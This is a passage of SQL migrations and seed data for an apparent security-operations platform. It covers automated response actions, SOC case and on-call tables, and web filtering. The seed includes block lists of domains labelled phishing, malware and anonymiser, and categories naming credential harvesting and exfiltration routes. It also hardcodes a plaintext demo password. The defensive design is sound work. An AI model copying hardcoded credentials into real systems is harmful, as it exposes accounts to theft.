   true, true, 'edr.respond.isolate', '{"host_id":"uuid"}', 60),
 ('endpoint.release','endpoint','Release a host from isolation',
   false, true, 'edr.respond.isolate', '{"host_id":"uuid"}', 60),
 ('endpoint.kill_process','endpoint','Terminate a process by pid',
   true, false, 'edr.respond.kill', '{"host_id":"uuid","pid":"integer"}', 30),
 ('endpoint.quarantine_file','endpoint','Quarantine a file by path',
   true, true, 'endpoint.quarantine.restore', '{"host_id":"uuid","path":"string"}', 60),
 ('endpoint.collect_artifact','endpoint','Collect a forensic artifact',
   false, true, 'edr.view', '{"host_id":"uuid","artifact":"string"}', 300),
 ('endpoint.scan','endpoint','Trigger an on-demand scan',
   false, true, 'endpoint.scan.trigger', '{"host_id":"uuid","kind":"string"}', 1800),
 -- identity
 ('identity.disable_account','identity','Disable a principal',
   true, true, 'rbac.write', '{"principal_id":"uuid"}', 30),
 ('identity.force_logoff','identity','End every active session for a principal',
   true, false, 'session.disconnect', '{"principal_id":"uuid"}', 30),
 ('identity.require_mfa','identity','Force MFA re-enrolment at next logon',
   false, true, 'rbac.write', '{"principal_id":"uuid"}', 30),
 ('identity.reset_password','identity','Force a password reset',
   true, false, 'rbac.write', '{"principal_id":"uuid"}', 60),
 -- network
 ('network.block_ip','network','Add an address to the blocklist',
   true, true, 'policy.write', '{"cidr":"string","reason":"string"}', 30),
 ('network.unblock_ip','network','Remove an address from the blocklist',
   false, true, 'policy.write', '{"cidr":"string"}', 30),
 ('web.block_domain','network','Block a domain in web policy',
   true, true, 'web.policy.write', '{"domain":"string","reason":"string"}', 30),
 -- cloud
 ('cloud.revoke_key','cloud','Revoke a cloud access key',
   true, false, 'rbac.write', '{"key_id":"string"}', 60),
 -- enrichment (never destructive)
 ('enrich.ip_reputation','enrich','Look up address reputation',
   false, true, null, '{"ip":"string"}', 15),
 ('enrich.file_reputation','enrich','Look up file hash reputation',
   false, true, null, '{"sha256":"string"}', 15),
 ('enrich.entity_timeline','enrich','Fetch an entity timeline from XDR',
   false, true, 'xdr.view', '{"kind":"string","value":"string"}', 30),
 ('enrich.process_tree','enrich','Fetch the process tree around a detection',
   false, true, 'edr.view', '{"host_id":"uuid","pid":"integer"}', 30),
 -- case / ticketing
 ('case.open','ticketing','Open a SOC case',
   false, true, 'soc.case.view', '{"title":"string","severity":"string"}', 30),
 ('case.add_note','ticketing','Append a note to a case',
   false, false, 'soc.case.view', '{"case_id":"uuid","body":"string"}', 30),
 ('case.escalate','ticketing','Escalate a case to the next tier',
   false, true, 'soc.case.assign', '{"case_id":"uuid"}', 30),
 -- notification
 ('notify.analyst','notify','Notify an analyst in-app',
   false, false, null, '{"principal_id":"uuid","message":"string"}', 15),
 ('notify.email','notify','Send an email notification',
   false, false, null, '{"to":"string","subject":"string"}', 30),
 -- control flow
 ('control.wait','control','Pause for a fixed interval',
   false, true, null, '{"seconds":"integer"}', 3600),
 ('control.condition','control','Branch on an expression',
   false, true, null, '{"expression":"object"}', 15)
on conflict (key) do nothing;

-- ==========================================================================
-- WEB CATEGORY TAXONOMY — WEB-FR-01
-- ==========================================================================
insert into web_category (key, name, risk, privacy_sensitive, default_decision, description) values
 ('malware','Malware & C2','critical',false,'block','Known malicious infrastructure'),
 ('phishing','Phishing','critical',false,'block','Credential harvesting pages'),
 ('newly_registered','Newly Registered Domains','high',false,'warn','Registered within 30 days'),
 ('uncategorised','Uncategorised','medium',false,'warn','No classification available'),
 ('anonymiser','Anonymisers & Proxies','high',false,'block','Traffic that evades inspection'),
 ('cryptomining','Cryptomining','high',false,'block','Mining pools and in-page miners'),
 ('adult','Adult Content','medium',false,'block','Not permitted on corporate devices'),
 ('gambling','Gambling','medium',false,'block','Regulatory and productivity risk'),
 ('social','Social Media','low',false,'allow','Time-boxed by policy in most tenants'),
 ('streaming','Streaming Media','low',false,'allow','Bandwidth-controlled'),
 ('filesharing','File Sharing','high',false,'warn','Common exfiltration route'),
 ('cloud_storage','Cloud Storage','medium',false,'allow','Sanctioned and unsanctioned both appear here'),
 ('genai','Generative AI','medium',false,'warn','Data-leakage surface'),
 ('finance','Banking & Finance','low',true,'allow','Never decrypted'),
 ('health','Health & Medical','low',true,'allow','Never decrypted'),
 ('government','Government','low',true,'allow','Never decrypted'),
 ('legal','Legal Services','low',true,'allow','Never decrypted'),
 ('corporate','Corporate','low',false,'allow','Tenant-owned properties'),
 ('business','Business & Technology','low',false,'allow','General work sites'),
 ('news','News','low',false,'allow','General reading')
on conflict (key) do nothing;

-- global categorisation feed
insert into web_site_category (tenant_id, domain, category_key, confidence, source) values
 (null,'login-microsoft-verify.com','phishing',99,'feed'),
 (null,'secure-acme-portal.co','phishing',97,'feed'),
 (null,'185-220-101-44.nip.io','malware',100,'feed'),
 (null,'coinhive-proxy.net','cryptomining',95,'feed'),
 (null,'anon-relay.to','anonymiser',92,'feed'),
 (null,'wetransfer.com','filesharing',100,'feed'),
 (null,'dropbox.com','cloud_storage',100,'feed'),
 (null,'chat.openai.com','genai',100,'feed'),
 (null,'facebook.com','social',100,'feed'),
 (null,'youtube.com','streaming',100,'feed'),
 (null,'hdfcbank.com','finance',100,'feed'),
 (null,'apollohospitals.com','health',100,'feed'),
 (null,'incometax.gov.in','government',100,'feed'),
 (null,'github.com','business',100,'feed'),
 (null,'thehindu.com','news',100,'feed')
on conflict do nothing;

-- ============================================================================
-- DEMO WIRING
-- ============================================================================
do $$
declare
  t_acme uuid; p_ravi uuid; p_priya uuid; p_arun uuid;
  ar_super uuid; ar_sec uuid; ar_l1 uuid; ar_audit uuid;
  h1 uuid; h3 uuid; h4 uuid;
  pb_phish uuid; pb_contain uuid; v1 integer; v2 integer;
  wp uuid; inc uuid;
  c1 uuid; c1ref text; sh_night uuid; sh_day uuid;
begin
  select id into t_acme from tenant where slug='acme-india';
  select id into p_ravi  from principal where upn='ravi.menon@acme.co.in';
  select id into p_priya from principal where upn='priya.nair@acme.co.in';
  select id into p_arun  from principal where upn='arun.kumar@acme.co.in';
  if p_arun is null then select id into p_arun from principal
     where tenant_id=t_acme and id <> p_ravi and id <> p_priya limit 1; end if;
  select id into ar_super from admin_role where tenant_id=t_acme and name='Super Admin';
  select id into ar_sec   from admin_role where tenant_id=t_acme and name='Security Officer';
  select id into ar_l1    from admin_role where tenant_id=t_acme and name='Helpdesk L1';
  select id into ar_audit from admin_role where tenant_id=t_acme and name='Auditor';
  select id into h1 from host where hostname='SRV-APP-01';
  select id into h3 from host where hostname='SRV-APP-03';
  select id into h4 from host where hostname='LNX-CAD-01';

  insert into admin_role_permission (role_id, permission_key, effect)
    select ar_super, key, 'allow' from permission
     where key like 'soar.%' or key like 'soc.%'
        or key like 'browser.%' or key like 'web.%'
    on conflict do nothing;

  -- Security Officer gets the working set but not the two critical keys:
  -- registering executable custom actions, and changing what gets decrypted.
  insert into admin_role_permission (role_id, permission_key, effect) values
    (ar_sec,'soar.view','allow'),(ar_sec,'soar.playbook.write','allow'),
    (ar_sec,'soar.playbook.enable','allow'),(ar_sec,'soar.execute','allow'),
    (ar_sec,'soar.approve','allow'),
    (ar_sec,'soar.action.custom','deny'),
    (ar_sec,'soc.case.view','allow'),(ar_sec,'soc.case.own','allow'),
    (ar_sec,'soc.case.assign','allow'),(ar_sec,'soc.case.close','allow'),
    (ar_sec,'soc.sla.write','allow'),(ar_sec,'soc.handover','allow'),
    (ar_sec,'soc.quality.review','allow'),
    (ar_sec,'browser.view','allow'),(ar_sec,'browser.policy.write','allow'),
    (ar_sec,'browser.extension.approve','allow'),
    (ar_sec,'browser.isolation.config','allow'),
    (ar_sec,'web.view','allow'),(ar_sec,'web.policy.write','allow'),
    (ar_sec,'web.category.override','allow'),
    (ar_sec,'web.tls.configure','deny'),
    (ar_l1,'soar.view','allow'),(ar_l1,'soc.case.view','allow'),
    (ar_l1,'soc.case.own','allow'),(ar_l1,'soc.handover','allow'),
    (ar_l1,'browser.view','allow'),(ar_l1,'web.view','allow'),
    (ar_audit,'soar.view','allow'),(ar_audit,'soc.case.view','allow'),
    (ar_audit,'browser.view','allow'),(ar_audit,'web.view','allow')
    on conflict do nothing;

  -- ==================================================================== SOAR
  insert into soar_playbook (tenant_id, name, description, trigger_on,
                             trigger_filter, max_runtime_seconds, max_iterations, created_by)
   values (t_acme,'Phishing Triage',
     'Enrich a reported phishing email, categorise the domain and open a case.',
     'incident','{"severity":["medium","high","critical"]}'::jsonb, 600, 25, p_ravi)
   returning id into pb_phish;

  v1 := soar_publish(pb_phish, '[
    {"id":"lookup_domain","action":"enrich.ip_reputation","input":{"ip":"{{signal.ip}}"}},
    {"id":"timeline","action":"enrich.entity_timeline",
     "input":{"kind":"user","value":"{{incident.user}}"}},
    {"id":"block_domain","action":"web.block_domain",
     "input":{"domain":"{{signal.domain}}","reason":"phishing playbook"}},
    {"id":"open_case","action":"case.open",
     "input":{"title":"Phishing: {{incident.title}}","severity":"high"}},
    {"id":"tell_analyst","action":"notify.analyst",
     "input":{"principal_id":"{{owner}}","message":"Phishing case opened"}}
  ]'::jsonb, 'initial version', p_ravi);

  update soar_playbook set state='enabled', enabled_by=p_ravi, enabled_at=now()
   where id = pb_phish;

  -- a containment playbook whose destructive steps are gated, per SOR-BR-01
  insert into soar_playbook (tenant_id, name, description, trigger_on, created_by)
   values (t_acme,'Credential Theft Containment',
     'Isolate the host, gate the account disable behind a human, collect evidence.',
     'manual', p_ravi)
   returning id into pb_contain;

  v2 := soar_publish(pb_contain, '[
    {"id":"tree","action":"enrich.process_tree","input":{"host_id":"{{host}}","pid":"{{pid}}"}},
    {"id":"isolate","action":"endpoint.isolate","input":{"host_id":"{{host}}"}},
    {"id":"collect","action":"endpoint.collect_artifact",
     "input":{"host_id":"{{host}}","artifact":"memory"}},
    {"id":"kill","action":"endpoint.kill_process",
     "input":{"host_id":"{{host}}","pid":"{{pid}}"},
     "approval":{"required":true,"timeout_minutes":30}},
    {"id":"disable","action":"identity.force_logoff",
     "input":{"principal_id":"{{principal}}"},
     "approval":{"required":true,"timeout_minutes":30}},
    {"id":"note","action":"case.add_note",
     "input":{"case_id":"{{case}}","body":"Containment executed"}}
  ]'::jsonb, 'initial version', p_ravi);

  update soar_playbook set state='enabled', enabled_by=p_ravi, enabled_at=now()
   where id = pb_contain;

  -- ===================================================================== SOC
  insert into soc_sla (tenant_id, severity, ack_minutes, resolve_minutes, warn_at_pct, updated_by)
   values (t_acme,'critical',15,240,75,p_ravi),
          (t_acme,'high',30,480,80,p_ravi),
          (t_acme,'medium',120,1440,80,p_ravi),
          (t_acme,'low',480,4320,90,p_ravi);

  insert into soc_escalation (tenant_id, severity, tier, members, ack_minutes, channel) values
   (t_acme,'critical',1, array[p_priya,p_ravi], 10, 'in-app,mobile'),
   (t_acme,'critical',2, array[p_ravi,coalesce(p_arun,p_priya)], 15, 'pagerduty'),
   (t_acme,'high',1, array[p_priya,p_ravi], 20, 'in-app'),
   (t_acme,'medium',1, array[p_priya,p_ravi], 60, 'in-app'),
   (t_acme,'low',1, array[p_priya,p_ravi], 240, 'in-app');

  -- a case derived from the Phase 3 cross-domain incident
  select id into inc from xdr_incident where tenant_id=t_acme
   order by severity='critical' desc, created_at desc limit 1;

  select out_case, out_reference into c1, c1ref
    from soc_open_case(t_acme,
      'Credential theft on SRV-APP-03', 'critical', 'xdr', inc, p_priya, p_ravi);

  insert into soc_case_note (case_id, tenant_id, author_id, body, kind) values
   (c1, t_acme, p_priya,
    'LSASS dump confirmed via process tree. Host isolated pending approval to disable the account.',
    'note');

  -- an ageing medium case, unowned, to exercise SLA risk reporting
  insert into soc_case (tenant_id, reference, title, severity, source, state,
                        sla_id, ack_due_at, resolve_due_at, created_at, created_by)
   values (t_acme, 'CASE-' || to_char(now(),'YYYYMM') || '-9001',
     'Repeated blocked USB insertions on LNX-CAD-01','medium','manual','new'::case_state,
     (select id from soc_sla where tenant_id=t_acme and severity='medium'),
     now() - interval '30 minutes', now() + interval '90 minutes',
     now() - interval '22 hours', p_ravi);

  insert into soc_shift (tenant_id, name, starts_at, ends_at, lead_id, members)
   values (t_acme,'Night IST', now() - interval '8 hours', now(), p_priya,
           array[p_priya])
   returning id into sh_night;
  insert into soc_shift (tenant_id, name, starts_at, ends_at, lead_id, members)
   values (t_acme,'Day IST', now(), now() + interval '8 hours', p_ravi,
           array[p_ravi])
   returning id into sh_day;

  -- ============================================================ WEB CONTROL
  insert into web_policy (tenant_id, name, is_default, default_decision,
                          unknown_decision, created_by)
   values (t_acme,'Standard Web Policy',true,'allow','warn',p_ravi)
   returning id into wp;

  insert into web_rule (tenant_id, policy_id, sequence, category_key, decision, reason) values
   (t_acme, wp, 10,'malware','block','known malicious infrastructure'),
   (t_acme, wp, 20,'phishing','block','credential harvesting'),
   (t_acme, wp, 30,'cryptomining','block','unauthorised resource use'),
   (t_acme, wp, 40,'anonymiser','block','evades inspection'),
   (t_acme, wp, 50,'adult','block','not permitted on corporate devices'),
   (t_acme, wp, 60,'gambling','block','regulatory risk'),
   (t_acme, wp, 70,'filesharing','warn','possible exfiltration route'),
   (t_acme, wp, 80,'genai','warn','review before pasting client data'),
   (t_acme, wp, 90,'newly_registered','isolate','open in an isolated session');

  -- social media permitted, but only outside core hours (WEB-FR-02)
  insert into web_rule (tenant_id, policy_id, sequence, category_key, decision,
                        days, start_time, end_time, reason)
   values (t_acme, wp, 100,'social','block','{1,2,3,4,5}','09:30','18:30',
           'social media restricted during working hours');

  insert into web_tls_config (tenant_id, enabled, updated_by)
   values (t_acme, true, p_ravi);

  insert into web_site_category (tenant_id, domain, category_key, confidence, source, set_by)
   values (t_acme,'acme.co.in','corporate',100,'override',p_ravi),
          (t_acme,'portal.acme.co.in','corporate',100,'override',p_ravi);

  insert into web_request (tenant_id, host_id, principal_id, user_name, url, domain,
                           category_key, decision, reason, off_network, tls_inspected,
                           bytes, latency_ms, occurred_at) values
   (t_acme,h3,p_priya,'ACME\priya','https://login-microsoft-verify.com/auth',
    'login-microsoft-verify.com','phishing','block','credential harvesting',
    false,true,0,7,now()-interval '40 minutes'),
   (t_acme,h1,p_ravi,'ACME\ravi','https://hdfcbank.com/netbanking','hdfcbank.com',
    'finance','allow','permitted (finance)',true,false,48211,11,
    now()-interval '35 minutes'),
   (t_acme,h4,p_priya,'ACME\priya','https://wetransfer.com/upload','wetransfer.com',
    'filesharing','warn','possible exfiltration route',true,true,1048576,14,
    now()-interval '20 minutes'),
   (t_acme,h1,p_ravi,'ACME\ravi','https://chat.openai.com/','chat.openai.com',
    'genai','warn','review before pasting client data',false,true,9122,9,
    now()-interval '10 minutes');

  insert into web_appeal (tenant_id, domain, current_category, requested_category,
                          requested_by, justification)
   values (t_acme,'wetransfer.com','filesharing','business',p_priya,
     'Client delivers CAD files by WeTransfer; blocking stops the CAD team working.');

  insert into web_shadow_it (tenant_id, application, domain, category_key,
                             users, bytes, risk_score, sanctioned) values
   (t_acme,'ChatGPT','chat.openai.com','genai',14,4211334,65,false),
   (t_acme,'WeTransfer','wetransfer.com','filesharing',6,912344112,72,false),
   (t_acme,'Dropbox','dropbox.com','cloud_storage',3,122334455,45,false);

  -- ======================================================= BROWSER SECURITY
  insert into browser_policy (tenant_id, updated_by) values (t_acme, p_ravi);

  -- sha256('salt-priya' || 'CorporateP@ss1') computed at enrolment on the endpoint
  insert into browser_credential_hash (tenant_id, principal_id, hash, salt)
   values (t_acme, p_priya,
     encode(digest('salt-priya' || 'CorporateP@ss1', 'sha256'), 'hex'), 'salt-priya');

  insert into browser_extension (tenant_id, extension_id, name, version, browser,
                                 permissions, risk_score, state, installs, reviewed_by) values
   (t_acme,'ghbmnnjooekpmoecnnnilnnbdlolhkhi','Google Docs Offline','1.62.0','chrome',
    '{storage,unlimitedStorage}',10,'approved',42,p_ravi),
   (t_acme,'cjpalhdlnbpafiamejdnhcphjbkeiagm','uBlock Origin','1.58.0','chrome',
    '{webRequest,webRequestBlocking,<all_urls>}',35,'approved',18,p_ravi),
   (t_acme,'kkiaobdnkkpkkjhbhkkkfnnpqoqhijkl','PDF Toolkit Pro','3.1.4','chrome',
    '{<all_urls>,cookies,history,clipboardRead}',88,'blocked',2,p_ravi),
   (t_acme,'ppmibgfeefcglejjlpeihfdimbkfbbnm','Grammarly','14.1120.0','edge',
    '{<all_urls>,storage}',55,'pending',7,null);

  insert into browser_event (tenant_id, host_id, principal_id, user_name, kind,
                             url, domain, reason, appeal_url, detail, occurred_at) values
   (t_acme,h3,p_priya,'ACME\priya','page_blocked',
    'https://login-microsoft-verify.com/auth','login-microsoft-verify.com',
    'Phishing page: impersonates Microsoft sign-in',
    '/web/appeals/new?domain=login-microsoft-verify.com',
    '{"category":"phishing","confidence":99}'::jsonb, now()-interval '40 minutes'),
   (t_acme,h3,p_priya,'ACME\priya','credential_reuse',
    'https://login-microsoft-verify.com/auth','login-microsoft-verify.com',
    'Corporate credential entered on an external site',
    null, '{"comparison":"sha256","plaintext_transmitted":false}'::jsonb,
    now()-interval '40 minutes'),
   (t_acme,h1,p_ravi,'ACME\ravi','extension_blocked',
    null,null,'Extension not on the allow-list: PDF Toolkit Pro',
    '/browser/extensions', '{"extension_id":"kkiaobdnkkpkkjhbhkkkfnnpqoqhijkl"}'::jsonb,
    now()-interval '2 hours'),
   (t_acme,h4,p_priya,'ACME\priya','download_blocked',
    'https://anon-relay.to/setup.exe','anon-relay.to',
    'Download blocked: reputation 12/100 from an anonymiser',
    '/web/appeals/new?domain=anon-relay.to','{"sha256":"deadbeef","size":8421376}'::jsonb,
    now()-interval '90 minutes');
end $$;

```


## `20260729001800_phase4_complete.sql`

```sql
-- ============================================================================
-- CITADEL — 1800 PHASE 4 COMPLETION
--
-- Closes four of the seven items Phase 4 deferred:
--   1. custom action sandbox      (SOR-FR-10)
--   2. schedule + webhook triggers (SOR-FR-08)
--   3. on-call rotation            (SOC-FR-04)
--   4. URL classification at scale (WEB-FR-01, WEB-E-001)
--
-- Still deferred, deliberately: remote browser isolation (no service exists),
-- the cloud connector (Phase 5), and the visual designer canvas (front-end).
-- ============================================================================
set search_path = citadel, public;

-- ==========================================================================
-- 1. CUSTOM ACTION SANDBOX
--
-- A custom action is JavaScript supplied by a tenant. It runs in a node:vm
-- context with no require, no process, no network and a hard wall-clock
-- timeout. That is a real boundary against accident and a weak one against a
-- determined attacker — `vm` is not a security sandbox. The compensating
-- controls are therefore: registration is a critical permission behind
-- four-eyes, every source revision is retained and hash-chained to its
-- approval, and execution is capped in time and output size.
-- ==========================================================================
create table soar_sandbox_source (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  action_key   text not null references soar_action(key) on delete cascade,
  revision     integer not null default 1,
  source       text not null,
  -- sha256 of the source, recorded on the approval so the code that was
  -- approved is provably the code that runs
  source_hash  text not null,
  approved_by  uuid references principal(id),
  approval_id  uuid references change_approval(id),
  max_ms       integer not null default 2000 check (max_ms between 1 and 30000),
  max_output_bytes integer not null default 65536,
  active       boolean not null default false,
  created_by   uuid references principal(id),
  created_at   timestamptz not null default now(),
  unique (action_key, revision)
);
create index soar_sandbox_active on soar_sandbox_source (action_key)
  where active;

-- one active revision per action, enforced rather than assumed
create unique index soar_sandbox_one_active
  on soar_sandbox_source (action_key) where active;

create table soar_sandbox_run (
  id           bigserial primary key,
  tenant_id    uuid not null references tenant(id) on delete cascade,
  source_id    uuid not null references soar_sandbox_source(id) on delete cascade,
  execution_id uuid references soar_execution(id) on delete cascade,
  step_id      text,
  outcome      text not null check (outcome in ('ok','error','timeout','oversize','blocked')),
  duration_ms  integer,
  output_bytes integer,
  error        text,
  at           timestamptz not null default now()
);
create index soar_sandbox_run_src on soar_sandbox_run (source_id, at desc);

/** Source must be pinned to the approval that authorised it. */
create or replace function soar_sandbox_activate(
  p_source uuid, p_by uuid, p_approval uuid default null)
returns table (out_action text, out_revision integer, out_hash text)
language plpgsql as $$
declare v_action text; v_rev integer; v_hash text; v_creator uuid;
begin
  select action_key, revision, source_hash, created_by
    into v_action, v_rev, v_hash, v_creator
    from soar_sandbox_source where id = p_source;
  if not found then
    raise exception 'sandbox source not found' using errcode = 'no_data_found';
  end if;
  -- the author of executable code cannot be the person who activates it
  if v_creator is not null and v_creator = p_by then
    raise exception 'the author of a custom action may not activate it'
      using errcode = 'insufficient_privilege';
  end if;

  update soar_sandbox_source set active = false
   where action_key = v_action and active;
  update soar_sandbox_source
     set active = true, approved_by = p_by, approval_id = p_approval
   where id = p_source;

  return query select v_action, v_rev, v_hash;
end $$;

-- ==========================================================================
-- 2. TRIGGERS — schedule and webhook
--
-- Phase 4 shipped the trigger_kind enum with nothing driving it. These tables
-- and the dispatcher in lib/dispatch.mjs close that. A schedule that fires
-- while its previous run is still going does not stack up a queue: the
-- dispatcher skips and records the skip, because a playbook that isolates
-- hosts should never run twice concurrently by accident.
-- ==========================================================================
create table soar_schedule (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  playbook_id  uuid not null references soar_playbook(id) on delete cascade,
  name         text not null,
  -- deliberately not cron: five opaque fields is a support burden. Interval
  -- plus an optional time-of-day window covers what SOC teams actually ask for.
  every_minutes integer not null check (every_minutes between 1 and 43200),
  days         smallint[],
  start_time   time,
  end_time     time,
  timezone     text not null default 'Asia/Kolkata',
  context      jsonb not null default '{}',
  enabled      boolean not null default true,
  -- concurrency guard
  skip_if_running boolean not null default true,
  last_run_at  timestamptz,
  last_execution_id uuid references soar_execution(id) on delete set null,
  next_run_at  timestamptz not null default now(),
  runs         integer not null default 0,
  skips        integer not null default 0,
  created_by   uuid references principal(id),
  created_at   timestamptz not null default now(),
  unique (tenant_id, name)
);
create index soar_schedule_due on soar_schedule (next_run_at) where enabled;

create table soar_webhook (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  playbook_id  uuid not null references soar_playbook(id) on delete cascade,
  name         text not null,
  -- the secret is never stored; only its digest, as with every other
  -- credential in this platform
  secret_hash  text not null,
  -- HMAC over the raw body, so a leaked URL alone is not enough to fire it
  signature_header text not null default 'x-citadel-signature',
  enabled      boolean not null default true,
  -- a webhook is an unauthenticated internet-facing trigger; rate-limit it
  rate_limit_per_hour integer not null default 60,
  calls        integer not null default 0,
  rejected     integer not null default 0,
  last_called_at timestamptz,
  created_by   uuid references principal(id),
  created_at   timestamptz not null default now(),
  unique (tenant_id, name)
);

create table soar_webhook_call (
  id          bigserial primary key,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  webhook_id  uuid not null references soar_webhook(id) on delete cascade,
  outcome     text not null check (outcome in
                ('accepted','bad_signature','rate_limited','disabled','playbook_error')),
  execution_id uuid references soar_execution(id) on delete set null,
  source_ip   inet,
  at          timestamptz not null default now()
);
create index soar_webhook_call_rate on soar_webhook_call (webhook_id, at desc);

/** Schedules that are due now, honouring the day and time-of-day window. */
create or replace function soar_due_schedules(p_now timestamptz default now())
returns table (schedule_id uuid, tenant_id uuid, playbook_id uuid,
               name text, context jsonb, skip_if_running boolean)
language sql stable as $$
  select s.id, s.tenant_id, s.playbook_id, s.name, s.context, s.skip_if_running
    from soar_schedule s
    join soar_playbook p on p.id = s.playbook_id
   where s.enabled
     and p.state = 'enabled'
     and s.next_run_at <= p_now
     and (s.days is null
          or extract(dow from (p_now at time zone s.timezone))::smallint = any(s.days))
     and (s.start_time is null or s.end_time is null
          or (s.start_time <= s.end_time
              and (p_now at time zone s.timezone)::time
                  between s.start_time and s.end_time)
          or (s.start_time > s.end_time
              and ((p_now at time zone s.timezone)::time >= s.start_time
                   or (p_now at time zone s.timezone)::time <= s.end_time)))
   order by s.next_run_at;
$$;

/** Advance a schedule whether it ran or was skipped; never let it fall behind. */
create or replace function soar_schedule_advance(
  p_schedule uuid, p_ran boolean, p_execution uuid default null,
  p_now timestamptz default now())
returns timestamptz language plpgsql as $$
declare v_next timestamptz; v_every integer;
begin
  select every_minutes into v_every from soar_schedule where id = p_schedule;
  v_next := p_now + (v_every || ' minutes')::interval;
  update soar_schedule
     set next_run_at = v_next,
         last_run_at = case when p_ran then p_now else last_run_at end,
         last_execution_id = coalesce(p_execution, last_execution_id),
         runs  = runs  + case when p_ran then 1 else 0 end,
         skips = skips + case when p_ran then 0 else 1 end
   where id = p_schedule;
  return v_next;
end $$;

-- ==========================================================================
-- 3. ON-CALL ROTATION — SOC-FR-04
--
-- The Phase 4 escalation matrix named tiers and members but did not know who
-- was awake. A rotation resolves a tier to the person actually on shift, with
-- overrides for the cases rotations never survive contact with: illness,
-- leave, and the handover that ran long.
-- ==========================================================================
create table soc_rotation (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  name         text not null,
  -- ordered ring of principals
  members      uuid[] not null check (array_length(members, 1) >= 2),
  -- how long each member holds the pager
  shift_hours  integer not null default 24 check (shift_hours between 1 and 336),
  -- the instant member[1] started their first shift; everything derives from it
  anchor_at    timestamptz not null,
  timezone     text not null default 'Asia/Kolkata',
  enabled      boolean not null default true,
  created_by   uuid references principal(id),
  unique (tenant_id, name)
);

create table soc_oncall_override (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  rotation_id  uuid not null references soc_rotation(id) on delete cascade,
  principal_id uuid not null references principal(id) on delete cascade,
  starts_at    timestamptz not null,
  ends_at      timestamptz not null,
  reason       text not null,
  created_by   uuid references principal(id),
  created_at   timestamptz not null default now(),
  check (ends_at > starts_at)
);
create index soc_override_window on soc_oncall_override
  (rotation_id, starts_at, ends_at);

-- an escalation tier may now point at a rotation instead of a fixed list
alter table soc_escalation
  add column if not exists rotation_id uuid references soc_rotation(id) on delete set null;

/**
 * Who holds the pager at a given instant. An override always wins; otherwise
 * the ring position is arithmetic on the anchor, so it needs no scheduler and
 * cannot drift.
 */
create or replace function soc_oncall_at(
  p_rotation uuid, p_at timestamptz default now())
returns table (principal_id uuid, display_name text, via text,
               shift_started timestamptz, shift_ends timestamptz)
language plpgsql stable as $$
declare
  r soc_rotation%rowtype;
  v_over soc_oncall_override%rowtype;
  v_elapsed numeric; v_index integer; v_pid uuid;
  v_start timestamptz;
begin
  select * into r from soc_rotation where id = p_rotation;
  if not found then return; end if;

  select * into v_over from soc_oncall_override o
   where o.rotation_id = p_rotation
     and p_at >= o.starts_at and p_at < o.ends_at
   order by o.created_at desc limit 1;

  if found then
    return query
      select v_over.principal_id, p.display_name, 'override'::text,
             v_over.starts_at, v_over.ends_at
        from principal p where p.id = v_over.principal_id;
    return;
  end if;

  if p_at < r.anchor_at then
    v_index := 0;
    v_start := r.anchor_at;
  else
    v_elapsed := extract(epoch from (p_at - r.anchor_at)) / (r.shift_hours * 3600.0);
    v_index := (floor(v_elapsed)::bigint % array_length(r.members, 1))::integer;
    v_start := r.anchor_at
               + (floor(v_elapsed) * r.shift_hours || ' hours')::interval;
  end if;

  v_pid := r.members[v_index + 1];
  return query
    select v_pid, p.display_name, 'rotation'::text,
           v_start, v_start + (r.shift_hours || ' hours')::interval
      from principal p where p.id = v_pid;
end $$;

/** The escalation target for a case severity and tier, resolved to a human. */
create or replace function soc_escalation_target(
  p_tenant uuid, p_severity text, p_tier smallint, p_at timestamptz default now())
returns table (principal_id uuid, display_name text, via text, channel text)
language plpgsql stable as $$
declare e soc_escalation%rowtype;
begin
  select * into e from soc_escalation
   where tenant_id = p_tenant and severity = p_severity and tier = p_tier;
  if not found then return; end if;

  if e.rotation_id is not null then
    return query
      select o.principal_id, o.display_name, o.via, e.channel
        from soc_oncall_at(e.rotation_id, p_at) o;
    if found then return; end if;
  end if;

  -- no rotation: the whole tier is notified, which is the Phase 4 behaviour
  return query
    select p.id, p.display_name, 'tier_list'::text, e.channel
      from principal p where p.id = any(e.members);
end $$;

-- ==========================================================================
-- 4. URL CLASSIFICATION AT SCALE — WEB-FR-01 / WEB-E-001
--
-- Phase 4 resolved categories from a fifteen-domain seed and warned on
-- everything else. Three things close the gap without pretending to be a
-- commercial feed: bulk import, parent-domain inheritance, and a transparent
-- heuristic classifier whose verdicts are marked as guesses.
-- ==========================================================================
create table web_classifier_rule (
  id          bigserial primary key,
  -- global rules have a null tenant; a tenant may add its own
  tenant_id   uuid references tenant(id) on delete cascade,
  kind        text not null check (kind in ('suffix','keyword','regex','tld')),
  pattern     text not null,
  category_key text not null references web_category(key),
  confidence  smallint not null default 60 check (confidence between 1 and 99),
  note        text,
  enabled     boolean not null default true
);
create index web_classifier_kind on web_classifier_rule (kind) where enabled;

create table web_classification_queue (
  domain      text not null,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  first_seen  timestamptz not null default now(),
  hits        integer not null default 1,
  resolved_at timestamptz,
  primary key (tenant_id, domain)
);
create index web_queue_open on web_classification_queue (tenant_id, hits desc)
  where resolved_at is null;

/**
 * Best-effort categorisation for a domain nobody has classified.
 *
 * Every verdict is returned with its confidence and the rule that produced it,
 * and is stored with source='ml' so it is never confused with a curated entry.
 * A heuristic that cannot be audited is worse than no heuristic.
 */
create or replace function web_classify(p_tenant uuid, p_domain text)
returns table (out_category text, out_confidence smallint, out_via text)
language plpgsql stable as $$
declare
  v_domain text := lower(p_domain);
  v_parent text;
  v_cat text; v_conf smallint; v_via text;
begin
  -- 1. an exact curated entry always wins
  select c.category_key, 100, 'curated'
    into v_cat, v_conf, v_via
    from web_site_category c
   where c.domain = v_domain and (c.tenant_id = p_tenant or c.tenant_id is null)
   order by (c.tenant_id is not null) desc, c.confidence desc limit 1;
  if found then
    return query select v_cat, v_conf, v_via; return;
  end if;

  -- 2. parent-domain inheritance: mail.acme.co.in follows acme.co.in
  v_parent := v_domain;
  loop
    v_parent := substring(v_parent from position('.' in v_parent) + 1);
    exit when v_parent = '' or position('.' in v_parent) = 0;
